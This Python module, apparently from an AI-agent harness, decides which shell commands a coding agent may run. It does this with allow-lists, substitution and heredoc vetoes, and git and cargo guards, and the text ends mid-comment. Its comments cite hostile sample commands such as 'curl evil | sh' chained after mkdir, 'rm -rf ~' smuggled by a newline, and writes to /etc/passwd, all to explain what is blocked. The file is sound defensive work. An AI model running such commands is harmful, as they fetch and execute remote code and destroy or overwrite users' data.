"""can_use_tool callback builder. Port of src/permissions.ts.

Tier 1 → fast-path allow.
Relay disabled → interactive fallback (or auto-deny in non-TTY).
Otherwise → invoke external agent, retry once on transient error, map
response to SDK PermissionResult.
"""

from __future__ import annotations

import hashlib
import json
import logging
import os
import re
import shlex
import sys
import time
from collections.abc import Awaitable, Callable
from pathlib import Path
from typing import Any, NamedTuple

from claude_agent_sdk import PermissionResultAllow, PermissionResultDeny
from claude_agent_sdk.types import (
    HookCallback,
    HookContext,
    HookInput,
    HookJSONOutput,
    ToolPermissionContext,
)

from . import audit, per_spawn, permission_events
from .guardrails import SessionGuardrails
from .heartbeat import emit_heartbeat
from .policy import Policy, evaluate, load_policy
from .tier1 import (
    _GIT_MERGE_BASE_SUBSTITUTIONS,
    _blank_heredoc_bodies,
    _command_creates_link,
    _is_ce_scratch_variable_ref,
    _is_contained_redirect_target,
    _is_lexically_disqualified_redirect_target,
    _is_mktemp_scratch_redirect_target,
    _is_safe_sub_command,
    _is_transitive_ce_scratch_mkdir_target,
    _is_transitive_ce_scratch_redirect_target,
    _is_transitive_ce_scratch_sink_target,
    _is_uid_tolerant_tmp_scratch,
    _mask_lethality_heredoc_redirect_chars,
    _mask_lethality_redirect_chars,
    _mask_quoted_redirect_chars,
    _needs_lethality_heredoc_mask,
    _needs_lethality_redirect_mask,
    _redirect_targets,
    _split_compound_command,
    bash_names_cargo_dir,
    cargo_carries_config,
    cargo_target_dir_value_is_literal,
    cargo_target_dir_values,
    git_argument_value_hidden,
    git_option_names_a_program,
    git_option_writes_a_file,
    git_read_overreaches,
    is_readonly_waitloop_script,
    is_safe_bash_command,
    is_tier1_auto_approve,
    is_tier3_dangerous,
    is_tier3_dangerous_for_lethality,
    is_within_project,
    local_gate_deny_hint,
    readonly_procsub_survivable,
    rm_confined_to_pilot_scratch,
    rm_targets_mktemp_scratch,
    sed_i_confined_to_worktree,
    sed_write_destinations,
    split_is_ambiguous,
)
from .transport import invoke_command
from .types import (
    PilotConfig,
    PilotEvent,
    PilotResponse,
    PilotResponseAllow,
    PilotResponseAnswer,
    PilotResponseDeny,
    TransportError,
)
from .ui import (
    log_denied,
    log_escalate,
    log_fallback,
    log_policy_allow,
    log_policy_deny,
    log_policy_deny_with_notify,
    log_question,
    log_question_escalate,
    log_relay_recv,
    log_relay_send,
    log_retry,
    log_tool,
    log_tool_request,
)

_policy_logger = logging.getLogger(__name__)

PermissionResult = PermissionResultAllow | PermissionResultDeny
CanUseTool = Callable[
    [str, dict[str, Any], ToolPermissionContext],
    Awaitable[PermissionResult],
]


# ── Per-spawn permission-policy mode (mika#1708) ─────────────────────────────
#
# ``MIKA_PERMISSION_POLICY_MODE`` selects which Bash evaluator fires:
# - ``classic`` (default): existing syntactic tier1 + policy.yaml stack.
# - ``per_spawn``: new bashlex-decomposing per-binary evaluator in
#   :mod:`claude_pilot.per_spawn`.
#
# The switch is Bash-scoped. Non-Bash tools always follow the classic
# tier1 / policy path — per_spawn only replaces the shell-parsing half.
#
# Mika-side ships its allow/deny CONTENTS via a plugin module referenced
# through ``MIKA_PERMISSION_POLICY_MODULE=package.module:attribute``. This
# module ships an empty default policy so the OSS release carries no
# Mika-specific safety functions (SSC boundary discipline).
#
# Migration path (per architect-ratified spec):
# - Phase 1: opt-in. Default ``classic``. Operators flip a canary via env
#   var. Audit events (:mod:`claude_pilot.audit`) let mika-side monitor.
# - Phase 2: flip default after N dispatches + zero blocks.
# - Phase 3: retire ``tier1.py`` shell paths.

PERM_MODE_CLASSIC = "classic"
PERM_MODE_PER_SPAWN = "per_spawn"
_VALID_PERM_MODES = frozenset({PERM_MODE_CLASSIC, PERM_MODE_PER_SPAWN})


def _resolve_perm_mode() -> str:
    """Read ``MIKA_PERMISSION_POLICY_MODE`` env var, defaulting to classic.

    Unknown values fall back to ``classic`` (fail-safe: never accidentally
    engage the new evaluator due to a typo).
    """
    raw = os.environ.get("MIKA_PERMISSION_POLICY_MODE", "").strip().lower()
    if raw in _VALID_PERM_MODES:
        return raw
    return PERM_MODE_CLASSIC


def _load_per_spawn_policy() -> dict[str, per_spawn.PolicyFn]:
    """Load the per-spawn policy registry.

    Reads ``MIKA_PERMISSION_POLICY_MODULE`` — a ``package.module:attribute``
    reference. If unset, returns the empty :data:`per_spawn.DEFAULT_POLICY`.
    On load error, logs to stderr and falls back to empty (fail-safe: every
    spawn will reject, which drops through to classic tier2 / relay rather
    than silently allowing anything).
    """
    module_ref = os.environ.get("MIKA_PERMISSION_POLICY_MODULE", "").strip()
    if not module_ref:
        return per_spawn.DEFAULT_POLICY
    try:
        return per_spawn.load_policy_from_module(module_ref)
    except Exception as e:
        _policy_logger.warning(
            "MIKA_PERMISSION_POLICY_MODULE=%r failed to load: %s: %s. "
            "Falling back to empty policy.",
            module_ref, type(e).__name__, e,
        )
        return per_spawn.DEFAULT_POLICY


# ── Chained-danger guard over policy Bash allow (claude-pilot#25) ────────────
#
# policy.evaluate() matches a single regex against the WHOLE command string
# (policy.py first-match-wins) — it does NOT compound-split or danger-scan.
# Tier1, by contrast, is safe precisely because it splits a compound and
# requires EVERY sub-command to be on an allow-list (tier1.is_safe_bash_command
# → _is_safe_sub_command). A policy allow rule like ``^mkdir`` matches the whole
# string ``mkdir x && curl evil | sh`` and the dangerous tail rides along.
# Re-applying only a *denylist* (is_tier3_dangerous) is insufficient: curl|sh,
# ./payload, pip/npm/python install, chmod, dd, cp-of-secrets, node -e … are not
# on that denylist. So this guard mirrors tier1's ALLOW-LIST model over the
# chain: a policy-allowed Bash command is honored only when every compound
# segment is independently (a) tier1-safe, or (b) itself a clean policy allow.
#
# Substitution: ``mkdir "$(curl evil)"`` — forbidden outright via the literal
# markers below. DELIBERATELY stricter than tier1's quote-aware
# contains_unquoted_metacharacter (which ignores substitution inside double
# quotes, mirroring the Rust pre-classifier — mika#944/#946); the new dev-pilot
# rules are write-capable, so a policy-allowed command never needs substitution.
#
# Heredoc / here-string: we do NOT parse bash heredoc grammar with regexes —
# that is a lexer the line-based approximations keep losing to (a ``<<<`` here-
# string desync once let a chained tail ride through). Structural rule instead:
# ``<<<`` (here-string) is vetoed outright; ``<<`` (heredoc) is admitted only for
# the single sanctioned ``cat > /tmp`` rule, and only when nothing executable is
# chained after the heredoc terminator. Every other ``<<`` command is vetoed.
#
# Redirect (``>``): the wholesale tier3 ban on ``>`` is lifted for exactly ONE
# more sanctioned shape besides the /tmp heredoc — ``git show <SHA>:<path> >
# <relative-path>`` (cpp#35), recognized by honoring the ``bash-git-show-redirect``
# policy rule_id after the universal vetoes above have run. See the inline
# comment at that branch for the safety argument.

# Closed-world allowlist of whole command-substitution tokens that are known
# safe to embed in a policy-allowed command (cpp#34, mika-arch session
# 783d4a04). Each entry is matched by EXACT LITERAL STRING EQUALITY of the entire
# ``$(...)`` token — never by lexing or regex on the inner content. That whole-
# token literal match is the load-bearing invariant: bash either substitutes this
# exact byte sequence or it does not, so the gate's notion of the token cannot
# diverge from bash's (no parser differential). Each enumerated inner command is
# strictly read-only git plumbing, emits a single short identifier on stdout, and
# itself contains no nested ``$(``, backtick, redirect, or pipe — the properties
# that make it safe to treat as an opaque, side-effect-free literal.
#
# CLOSED WORLD: this list is exhaustive on purpose. A substitution that is merely
# read-only but not enumerated here (e.g. ``$(git status)``) is still vetoed.
# Over-blocking is the correct posture. Adding an entry is a separate, evidence-
# gated follow-up ticket — never an inline edit — and each candidate must satisfy
# the per-entry invariants above. Backtick and ``$'`` forms are NOT allowlistable.
_SUBSTITUTION_ALLOWLIST = (
    "$(git branch --show-current)",
    "$(git rev-parse --abbrev-ref HEAD)",
    "$(git rev-parse HEAD)",
    "$(git rev-parse --short HEAD)",
    # The 8 `git merge-base` tokens (cpp#95, cpp#98) live in tier1 since mika#1686
    # F1: tier1's ce-code-review scope-probe predicate rewrites exactly these
    # tokens, so both consumers share one definition and cannot drift. Same
    # order as before the hoist.
    *_GIT_MERGE_BASE_SUBSTITUTIONS,
    # cpp#95: `$(date +%F)` and `$(date +%Y-%m-%d)`. `date` is a POSIX read-only
    # utility with no filesystem or ref-mutation side effects. `+%F` and
    # `+%Y-%m-%d` are literal format specifiers producing a fixed-length
    # YYYY-MM-DD string on stdout — the same short-identifier-output class as
    # the git-plumbing tokens above (no nested `$(`, backtick, redirect, or
    # pipe in the token). Used by mika-dev pilots for date-templated filenames
    # (`docs/plans/$(date +%F)-...`, `grep "$(date +%F)" ...`). Drops the second
    # sampled cpp#95 prod-failure class (mika-db tasks id
    # `5c3c4622-6d9f-43be-9c1d-07a9b72e4478`, mika#1823) and the third
    # (`b22e4b7a-3e01-410f-a18b-92c9a0fdf9ff`, mika#1712).
    "$(date +%F)",
    "$(date +%Y-%m-%d)",
    # cpp#95: `$(pwd)`. `pwd` is a POSIX shell builtin (also `/usr/bin/pwd` as
    # a distinct binary — this literal invokes whichever bash resolves) that
    # prints the current working directory on stdout — a bounded short path
    # string, no side effects. Same class as the tokens above (no nested `$(`,
    # backtick, redirect, or pipe in the token). Used by mika-dev pilots for
    # relative-to-absolute path composition (`cd "$(pwd)/subdir"`,
    # `cat "$(pwd)/manifest.json"`). Preemptive addition alongside the two
    # `date` and two `merge-base HEAD-first` tokens — same evidence class
    # (compound-bash tier1 gap 2026-07-26 → 2026-07-28 rupture-D storm, 12
    # rescue-drafts single-day peak). See cpp#95 body for full pattern
    # analysis.
    "$(pwd)",
)

# Inert placeholder a redacted substitution collapses to. Identifier-shaped with
# no shell metacharacters, so it can neither introduce a new chain break / marker
# nor desync the segment splitter. As a standalone segment it matches no tier1
# allow-list entry and no policy allow rule, so ``git status && $(git branch
# --show-current)`` correctly vetoes once redacted to ``git status && _SUB_``.
_SUBSTITUTION_PLACEHOLDER = "_SUB_"

# bash 5.3 K-style command substitution opener (cpp#37). ``${ command; }`` and
# ``${| command; }`` run ``command`` and substitute its stdout — equivalent
# injection power to ``$(...)`` — and are NOT allowlistable (same class as
# backtick / ``$'``). This matches the OPENING TOKEN SHAPE only, never the body:
# bash 5.3 distinguishes a funsub from ``${name}`` parameter expansion purely by
# the byte after ``${`` — funsub requires whitespace (space / tab / newline) or
# ``|``, whereas parameter expansion (``${HOME}``, ``${#arr[@]}``, ``${VAR:-x}``)
# requires an identifier or special-parameter char. So ``\$\{`` followed by
# ``[\s|]`` is an unambiguous funsub marker; it can never collide with a legitimate
# ``${name}``. ``\s`` is a superset of bash's blank set (it also covers CR/FF/VT) —
# over-matching here only ever vetoes (the safe direction) and cannot block a real
# parameter expansion, which never has whitespace after ``${``. No funsub
# allowlist exists; like ``$(``, any future safe-funsub allowance is a separate
# evidence-gated ticket (cpp#34 closed-world discipline, mika-arch 783d4a04).
_FUNSUB_OPENER_RE = re.compile(r"\$\{[\s|]")


def _redact_allowlisted_substitutions(command: str) -> str | None:
    """Redact allowlisted ``$(...)`` tokens, or signal an unrecognized one.

    Replaces every occurrence of each allowlisted token (exact substring, no
    lexing) with ``_SUB_``. Returns the redacted command only when **no** ``$(``
    survives — meaning every command substitution present was on the closed-world
    allowlist. Returns ``None`` when an unrecognized ``$(`` remains (nested,
    off-allowlist, whitespace variant, or mixed allowlisted + evil), so the caller
    vetoes. The caller handles backtick / ``$'`` forms before reaching here — this
    is keyed on ``$(`` only.
    """
    redacted = command
    for token in _SUBSTITUTION_ALLOWLIST:
        redacted = redacted.replace(token, _SUBSTITUTION_PLACEHOLDER)
    if "$(" in redacted:
        return None
    return redacted


# A bare ``&`` used as a backgrounding separator (not ``&&``, not an fd-dup like
# ``2>&1`` / ``>&2`` / ``&>``). Splitting on it is unsafe (would break fd-dups),
# so we reject any command that contains one — a policy-allowed dev command
# never backgrounds.
_BARE_AMP_RE = re.compile(r"(?<![>&\d])&(?!&|>)")

# The ONLY sanctioned heredoc shape, validated as one whole opener line. The
# delimiter is HARD-CODED to ``EOF`` on purpose: four prior review passes each
# found a desync from trying to *lex* bash's heredoc delimiter with a regex
# (``<<<`` here-strings, trailing commands, leading chains, and ``<<EOF.``
# non-word delimiter suffixes). Fixing the delimiter to a literal ``EOF`` means
# the classifier's close-point cannot diverge from bash's — there is no
# delimiter to mis-parse. The opener must be the entire first line (``^…$``):
# ``cat`` redirecting to a single ``/tmp/<token>`` path (no spaces, no ``..``),
# then ``<<`` / ``<<-`` and a QUOTED delimiter — exactly ``'EOF'`` or ``"EOF"``.
# Anything chained or substituted before ``<<`` breaks the full-line match → veto.
#
# The delimiter MUST be quoted (cpp#47). The close-point fix above made the
# *terminator* safe, but body expansion is a separate axis: with a bare unquoted
# ``<<EOF`` bash expands the heredoc body, so ``$(…)`` / backtick / ``${ …; }``
# funsub in the body EXECUTE during heredoc expansion (verified on bash 5.3.9) —
# while this gate, returning early before the substitution-marker veto, would
# auto-approve the command. Quoting the delimiter (``'EOF'`` or ``"EOF"``; either
# form disables expansion, verified on bash 5.3.9) makes the body provably inert,
# restoring the "inert /tmp file write" guarantee this exception was designed for
# (cpp#34/#35). Writing literal ``$(…)`` *content* to a file requires a quoted
# delimiter anyway, so no legitimate use is lost. See the §2 heredoc lesson in
# docs/solutions/security-issues/command-string-policy-allow-rules-are-compound-unsafe.md.
_SANCTIONED_HEREDOC_OPENER_RE = re.compile(
    r"""^cat\s+>\s+/tmp/(?!.*\.\.)[\w./-]+\s+<<-?\s*(?:'EOF'|"EOF")\s*$"""
)
_HEREDOC_TERMINATOR = "EOF"


def _is_sanctioned_pure_heredoc(command: str) -> bool:
    """True only for ``cat > /tmp/<token> <<'EOF'`` … ``EOF`` with no trailing command.

    The opener is matched as a whole line so nothing rides before ``<<``, and the
    delimiter must be QUOTED (``'EOF'`` / ``"EOF"``) so bash performs no expansion
    on the body — an unquoted ``<<EOF`` would expand (execute) substitutions in the
    body, so it is not sanctioned (cpp#47). The body closes on a bare ``EOF`` line
    (the closing delimiter is always unquoted in bash, regardless of opener
    quoting, so the close-point is fixed and matches bash); nothing executable may
    follow the terminator. Conservative on any ambiguity (unterminated, trailing
    non-blank) → False so the caller vetoes.
    """
    lines = command.split("\n")
    if not _SANCTIONED_HEREDOC_OPENER_RE.match(lines[0]):
        return False
    j = 1
    while j < len(lines) and lines[j].strip() != _HEREDOC_TERMINATOR:
        j += 1
    if j >= len(lines):
        return False  # unterminated heredoc
    return all(not lines[k].strip() for k in range(j + 1, len(lines)))


# ── Sanctioned read-only `for`-loop pipeline (cpp#151 volet A) ────────────────
#
# FOUNDING EVIDENCE. The pilot dispatched on mika#2158 died 2026-09-04T07:35Z
# after 48 minutes, 20 turns and $6.25 on this command, which is READ-ONLY end
# to end and is the nominal shape of grooming — reading the callouts of a batch
# of tickets:
#
#     for n in 2127 2140 2108 1772 2151 2117; do
#       echo "===== $n ====="
#       gh issue view $n --repo senara-solutions/mika --json body -q .body \
#         | grep -n "Grooming history\|> - \*\*Branch\|> - \*\*Plan"
#     done
#
# WHY `bash-for-loop-safe-body` (permissions.yaml) DOES NOT COVER IT. Three
# cumulative reasons: (1) the body carries TWO statements where that pattern
# admits a single command from its list; (2) `gh` is not in the enumerated list;
# (3) the body contains a pipe `|`, excluded by its ``[^;|&`><\\]`` argument
# class — as are the `>` and `\` that appear INSIDE the grep pattern's
# double-quoted string, where bash treats them as literal text. That last point
# is why widening the YAML charset cannot work: safety here needs
# quote-awareness, not a bigger character class. The refusal therefore landed on
# `bash-grep` (``\sgrep\s``, matching ` grep ` anywhere), a rule never designed
# to arbitrate a loop, whose policy `allow` was then chain-vetoed when
# `_split_compound_command` re-split `do`/`done`.
#
# WHY THIS LIVES IN PYTHON, NOT IN THE YAML PATTERN. Same reason as
# `_is_sanctioned_pure_heredoc` above: the safe shape needs quote state, and a
# quote-aware grammar written as one flat YAML string is ~3 kB of unreviewable
# regex. The shape is still ONE fully-anchored pattern (`^…\Z`) — it is merely
# COMPOSED from named parts so each invariant can be read — and it is a
# whole-command exemption honored at the same point as `bash-git-show-redirect`
# (cpp#35), `bash-for-loop-safe-body` (cpp#92) and `bash-explore-script-fallback`
# (cpp#100). It is reached only AFTER the here-string / heredoc /
# substitution-marker / bare-`&` vetoes.
#
# WHAT IT DOES NOT DO. It never turns a `deny` into an `allow`: the caller only
# consults it on a policy `allow`, so `gh-issue-create-deny` and every other
# explicit deny keep their verdict. And it grants no write capability — write
# capability is classified STRUCTURALLY by each segment's leading command word
# at the single chokepoint below (see the `_LEADING_CMD_RE` design note), never
# by which rule matched, so widening a benign shape cannot smuggle a write past
# the destination veto.

# One horizontal blank: a space, a tab, or a backslash line-continuation. A BARE
# newline is deliberately NOT a blank here — inside a command it would let
# `echo x\nrm -rf ~` read as `echo` with the arguments `x rm -rf ~`. Newlines are
# statement separators only (`_FOR_STMT_SEP`).
_FOR_BLANK = r"(?:[ \t]|\\\r?\n)"

# Statement separator inside the loop body: one or more `;` / newline, each
# optionally followed by blanks.
#
# UNAMBIGUOUS BY CONSTRUCTION (cpp#283 ReDoS). Every blank has exactly ONE owner:
#   - blanks BEFORE the first `;`/newline belong to the preceding `_FOR_CMD`,
#     whose trailing `{_FOR_BLANK}*` already covers `[ \t]` (and the backslash
#     continuation). The separator therefore has NO leading blank: the old
#     `[ \t]*` head re-matched the same characters as `_FOR_CMD`'s tail.
#   - blanks AFTER a `;`/newline belong to that repetition's tail. Each
#     repetition starts on a `;`/newline, which no blank can match, so the
#     boundary between two repetitions is forced.
# The old form `(?:[ \t]*(?:;|\r?\n)[ \t]*)+` let a blank run between two
# separators be the tail of one repetition OR the head of the next: a failed
# match retried all 2^n splits (n=16 indented blank lines froze the classifier
# > 20 s). The language recognized by the composed regex is unchanged — this
# constant is only ever used right after a `_FOR_PIPELINE` (which ends in
# `_FOR_CMD`), and `{_FOR_BLANK}*[ \t]*` == `{_FOR_BLANK}*`. Do NOT use it
# anywhere a `_FOR_CMD` does not immediately precede it.
_FOR_STMT_SEP = r"(?:(?:;|\r?\n)[ \t]*)+"

# One argument, quote-aware. A double-quoted region may hold `|`, `>`, `\` and
# `$var` because bash treats them as text there — that is exactly the grep
# pattern of the founding evidence. `$(`/backtick/`$'` cannot reach here (vetoed
# by the caller AND by this helper's own guard), so an admitted `$` is a bare
# parameter expansion. A single-quoted region is inert by bash semantics. A bare
# token excludes every chain metacharacter, redirect, escape, quote, subshell
# paren and brace.
_FOR_ARG = (
    r'(?:"[^"\\]*(?:\\[^\n][^"\\]*)*"'  # "…" with \X escape pairs
    r"|'[^'\n]*'"  # '…' fully inert
    r"|[^\s;|&`><\\'\"(){}]+)"  # bare token
)

# The closed-world set of body commands. Read-only, no `eval`/`sh`/`bash`, no
# writer. The `(?![\w.\-/])` tail stops `cat` from claiming `catastrophe`.
#   - `find` additionally rejects its ACTION flags: `-delete` and the `-exec`
#     family execute arbitrary programs, `-fprint*`/`-fls` write files. The old
#     YAML charset excluded `\;` but NOT `-exec … {} +`, so this closes a
#     pre-existing hole rather than opening one. The lookahead scans to end of
#     line, so an unrelated `-delete` later on the same line over-blocks — the
#     safe direction.
#   - `gh` is admitted only on the read verbs already sanctioned as standalone
#     rules (`bash-gh-issue-read`, `bash-gh-pr-read`). `gh` as a bare word is
#     NOT admitted: `gh pr merge` / `gh api -X POST` write to GitHub, and no
#     filesystem-level guard would catch them — the structural write
#     classification below sees files, not remote state.
_FOR_CMD_WORD = (
    rf"(?:gh{_FOR_BLANK}+(?:issue{_FOR_BLANK}+(?:view|list)"
    rf"|pr{_FOR_BLANK}+(?:view|list|diff|checks))(?![\w.\-/])"
    r"|find(?![\w.\-/])"
    r"(?![^\n]*(?:-delete|-exec|-execdir|-ok|-okdir|-fprint|-fls|-fprintf)\b)"
    r"|(?:echo|printf|grep|cat|head|tail|ls|wc|test|dirname|basename)(?![\w.\-/])"
    r"|\[)"
)

_FOR_CMD = rf"{_FOR_CMD_WORD}(?:{_FOR_BLANK}+{_FOR_ARG})*{_FOR_BLANK}*"
_FOR_PIPELINE = rf"{_FOR_CMD}(?:\|{_FOR_BLANK}*{_FOR_CMD})*"
_FOR_BODY = rf"{_FOR_PIPELINE}(?:{_FOR_STMT_SEP}{_FOR_PIPELINE})*"

# Iteration set: no chain metacharacter, redirect, escape, newline, paren or
# brace. `$var` is permitted (substitution vetoed upstream), `*` globs are inert.
_FOR_IN_LIST = r"[^\s;|&`><\\\n(){}][^;|&`><\\\n(){}]*"

_FOR_HEAD = (
    rf"for{_FOR_BLANK}+\w+{_FOR_BLANK}+in{_FOR_BLANK}+{_FOR_IN_LIST}"
    rf"[ \t]*;[ \t]*do(?:{_FOR_BLANK}|\r?\n)+"
)

# Optional `cd <target> && ` prefix (AC3). The target must be WORKTREE-RELATIVE:
# no leading `/`, no `~`, no `..` anywhere, no `$` (so `cd $FOO` is refused), no
# quotes (so `cd 'a b'` is refused), no metacharacter. This constraint is not
# optional: `_destination_veto_reason` covers WRITES only, so without it
# `cd /etc && for f in passwd; do cat $f; done` would be a read outside the
# worktree. The character class is NEGATIVE, not an ASCII allowlist — this
# repository's own paths are French (`docs/décisions/…`) and an ASCII-only class
# would refuse them while claiming to be about metacharacters.
# RESIDUAL (accepted, same as `bash-git-show-redirect` / `bash-cp-mv` /
# `bash-mkdir`): a static target check is blind to SYMLINK traversal — cpp#38.
_FOR_CD_PREFIX = (
    rf"(?:cd{_FOR_BLANK}+(?![-~/])(?:(?!\.\.)[^\s;|&`><\\'\"(){{}}$~])+/?"
    rf"{_FOR_BLANK}*&&{_FOR_BLANK}*)?"
)

# `\Z` (end of string), not `$` (which also matches before a trailing newline)
# — strictly stronger than the `^…$` anchoring the sibling YAML rules use.
_SANCTIONED_READONLY_FOR_LOOP_RE = re.compile(
    rf"^{_FOR_CD_PREFIX}{_FOR_HEAD}{_FOR_BODY}{_FOR_STMT_SEP}done\s*\Z"
)


def _is_sanctioned_readonly_for_loop(command: str) -> bool:
    """True for a ``for`` loop whose body is a read-only pipeline (cpp#151 A).

    Optionally prefixed by ``cd <worktree-relative-dir> && ``. The body may hold
    several statements separated by ``;`` or newlines, and each statement may be
    a pipeline of the enumerated read-only commands. Fully anchored, so nothing
    rides before ``for`` or after ``done``. Conservative on any ambiguity →
    False, and the caller then vetoes.

    The substitution guard is repeated here rather than assumed. The caller
    already vetoes ``$(`` / backtick / ``$'`` before reaching this point (and
    rewrites allowlisted ``$(…)`` to an inert placeholder first), but a helper
    whose safety depends on where it is called from is one refactor away from
    being wrong. Standing on its own, an admitted ``$`` is a bare parameter
    expansion.
    """
    if "`" in command or "$(" in command or "$'" in command:
        return False
    return bool(_SANCTIONED_READONLY_FOR_LOOP_RE.match(command))


def _cargo_target_dir_escapes(command: str, cwd: str | None) -> bool:
    """Whether a cargo build directory in *command* may land outside the
    worktree or on the control plane (cpp#248).

    Each value must be literal (`cargo_target_dir_value_is_literal`). With a
    worktree root it must then resolve inside it, symlinks followed; an
    absolute path that resolves inside stays admitted (cpp#176). Without one,
    an absolute path is refused and a relative one is judged on its spelling.
    Either way the directory must not contain the control plane
    (`_contains_control_plane`): cargo owns everything under it, and `cargo
    clean` removes it.
    """
    values = cargo_target_dir_values(command)
    if values is None:
        return True
    for v in values:
        if not cargo_target_dir_value_is_literal(v):
            return True
        if cwd is None:
            rel = os.path.normpath(v.text)
            if os.path.isabs(rel):
                return True
        else:
            try:
                root = Path(cwd).resolve(strict=True)
            except OSError:
                return True
            p = Path(v.text)
            try:
                rel = (p if p.is_absolute() else root / p).resolve().relative_to(root).as_posix()
            except ValueError:
                return True
        if _contains_control_plane(rel):
            return True
    return False


def _bash_allow_is_chain_safe(
    policy: Policy, tool_name: str, tool_input: dict[str, Any], cwd: str | None = None
) -> bool:
    """Whether a policy ``allow`` decision is safe to honor.

    ``True`` for every non-Bash tool. For Bash, ``True`` only when every
    compound segment is independently tier1-safe or a clean (non-tier3) policy
    allow — so a dangerous command chained onto an allowed prefix is vetoed.
    ``cwd`` is the worktree root a cargo build directory is confined to
    (`_cargo_target_dir_escapes`); without it, only a relative one passes.
    """
    if tool_name != "Bash":
        return True
    command = tool_input.get("command", "")
    if not isinstance(command, str):
        return False

    if "<<<" in command:  # here-string: never parseable as inert, always veto
        return False
    if "<<" in command:
        # The ONLY ``<<`` admitted is the sanctioned, fully-anchored /tmp
        # cat-heredoc (delimiter fixed to EOF). Everything else routes to relay.
        # Its target, on the first line, must not be a `.cargo` directory;
        # the body is data and is not read for this.
        if bash_names_cargo_dir(command.split("\n", 1)[0]):
            return False
        return _is_sanctioned_pure_heredoc(command)

    # A command whose split may differ from bash's is never honored: every
    # check below, the sanctioned shapes included, reads its segments or its
    # raw text. The sanctioned heredoc above is a whole-command proof that
    # never consults the split, and its body is data bash does not join.
    if split_is_ambiguous(command):
        return False

    # Command substitution. Backtick / ``$'`` / bash 5.3 K-style funsub (``${ … }``)
    # forms are never allowlistable → veto outright. For ``$(`` forms, admit only
    # the closed-world allowlist: redact each allowlisted whole-token to an inert
    # ``_SUB_`` placeholder, then let the per-segment chain check below run on the
    # redacted command. We do NOT short-circuit ``return True`` — the redacted
    # command still needs full chain-safety (e.g. ``git status && $(git branch
    # --show-current)`` becomes ``git status && _SUB_``, whose ``_SUB_`` segment
    # fails the segment check). The funsub veto is keyed on the opener token only
    # (``_FUNSUB_OPENER_RE``); it leaves ``${name}`` parameter expansion untouched.
    if "`" in command or "$'" in command or _FUNSUB_OPENER_RE.search(command):
        return False
    if "$(" in command:
        redacted = _redact_allowlisted_substitutions(command)
        if redacted is None:
            return False  # an unrecognized ``$(`` substitution remains
        command = redacted
    if _BARE_AMP_RE.search(command):
        return False

    # A git argument whose value the text does not show is not honored on a
    # policy allow either. The YAML rules (`bash-git-push`, `bash-git-readonly`)
    # are prefix matches and `is_tier3_dangerous` below reads raw text, so a
    # tier1 refusal of `git push origin $X` or `git push origin HEAD:main`
    # would otherwise be re-admitted here. Runs AFTER the allowlisted `$(…)`
    # redaction so a sanctioned substitution stays one literal `_SUB_` word,
    # and BEFORE the sanctioned-shape exceptions so none of them bypass it.
    if git_argument_value_hidden(command):
        return False
    # Nor a git invocation that writes its output to a file (`--output`):
    # `bash-git-readonly` admits the subcommand without reading its options.
    # Rule-id independent, like the veto above.
    if git_option_writes_a_file(command):
        return False
    # Nor a git option whose value git runs as a program. Rule-id independent,
    # like the veto above.
    if git_option_names_a_program(command):
        return False
    # A cargo invocation that carries `--config` is not honored on a policy
    # allow either: `bash-cargo` is a prefix match that stops at the
    # subcommand. Rule-id independent, like the git veto above.
    if cargo_carries_config(command):
        return False
    # Nor one that may write into a `.cargo` directory: cargo reads its
    # config from there. See `bash_names_cargo_dir`.
    if bash_names_cargo_dir(command):
        return False
    # Nor one whose build directory leaves the worktree: cargo writes its
    # whole build there, and `bash-cargo` reads neither `--target-dir` nor the
    # value of `CARGO_TARGET_DIR=` (cpp#248).
    if _cargo_target_dir_escapes(command, cwd):
        return False

    # Sanctioned `git show <rev>:<path> > <relative-path>` (cpp#35, ref shape
    # widened cpp#166). The wholesale `>` veto below (a single segment with a
    # redirect is never tier1-safe and is always tier3-dangerous) otherwise
    # blocks the dispatch-lib plan-import flow — including the cross-branch
    # groom-plan-reuse shape `git show FETCH_HEAD:docs/plans/X.md >
    # docs/plans/X.md` that founded cpp#166 (a groom that reuses a plan from
    # another branch has no GROOMED marker to reach without this exception).
    # The `bash-git-show-redirect` policy rule encodes the FULL safe shape in
    # one anchored regex. NOTE the source is NOT immutable: the `[\w./-]+`
    # shape matches a full SHA, an abbreviated SHA, `HEAD`/`FETCH_HEAD`, a
    # branch or tag name, or a remote-tracking ref like `origin/main` — and
    # `git show deadbeef:f` resolves `deadbeef` as a mutable, force-pushable
    # branch when one exists (git prefers the ref; cpp#43). Safety therefore
    # rests SOLELY on the literal worktree-relative target (rejects
    # absolute/`~`/literal-`..`/shell-expansion), never on source-immutability
    # or source-shape — so widening the ref charset in cpp#166 changes nothing
    # about the threat model, and honoring this rule_id here is the same
    # "sanctioned exception to a wholesale veto" pattern as
    # `_is_sanctioned_pure_heredoc` above. This MUST come AFTER
    # the here-string / heredoc / substitution-marker / bare-`&` vetoes: those run
    # first, so a substitution-laden source (`git show abc:$(evil) > x`) is
    # rejected before reaching here. The rule_id coupling fails CLOSED — if the
    # YAML rule is renamed or dropped, this never fires and the command routes to
    # the normal veto (deny), the safe direction.
    #
    # RESIDUAL (accepted, mika-arch session fe891012): the rule's static target
    # check rejects literal `../` but CANNOT detect SYMLINK traversal — a relative
    # target through a committed symlink (`> esc/passwd`, esc -> ../OUTSIDE) writes
    # outside the worktree. Same symlink-blind residual the deployed `bash-cp-mv`/
    # `bash-mkdir` rules already carry (static policy is a pre-exec shape filter,
    # not a runtime sandbox). Worktree containment is a runtime concern (cf. the
    # Write tool's `is_within_project`); closing it policy-wide is tracked in cpp#38.
    #
    # cpp#166 / cpp#155 interaction — why this does NOT lean on the general
    # redirect veto. `_segment_write_kind` (below, `permissions.py`) classifies
    # `git show ... >` as a write-kind BY NAME (`_GIT_SHOW_RE` + `">" in seg`),
    # so `_destination_veto_reason` DOES see and validate this specific
    # redirect's target at the allow point (`create_permission_handler`) —
    # unlike a bare `echo`/`cat`/`tee` redirect, which `_segment_write_kind`
    # still does not classify at all (cpp#155, still open: measured on `main`,
    # `_destination_veto_reason("echo hi > /etc/passwd", cwd)` returns `None`
    # because the destination is never even extracted). That runtime check is
    # real defense-in-depth for THIS shape, not a no-op — but it is not the
    # PRIMARY confinement either: the YAML pattern's own target lookaheads
    # (`(?!/)(?!~)(?!.*\.\.)`) self-confine the redirect target as a pre-exec
    # STRING match, before the command is ever allowed to run at all. cpp#166
    # only widens the ref/source side of that pattern; the target lookaheads —
    # the actual confinement — are untouched. So the ordering is: (1) the regex
    # itself refuses an absolute/`~`/`..`/shell-expansion target outright, (2)
    # the runtime veto independently re-checks worktree containment (symlink
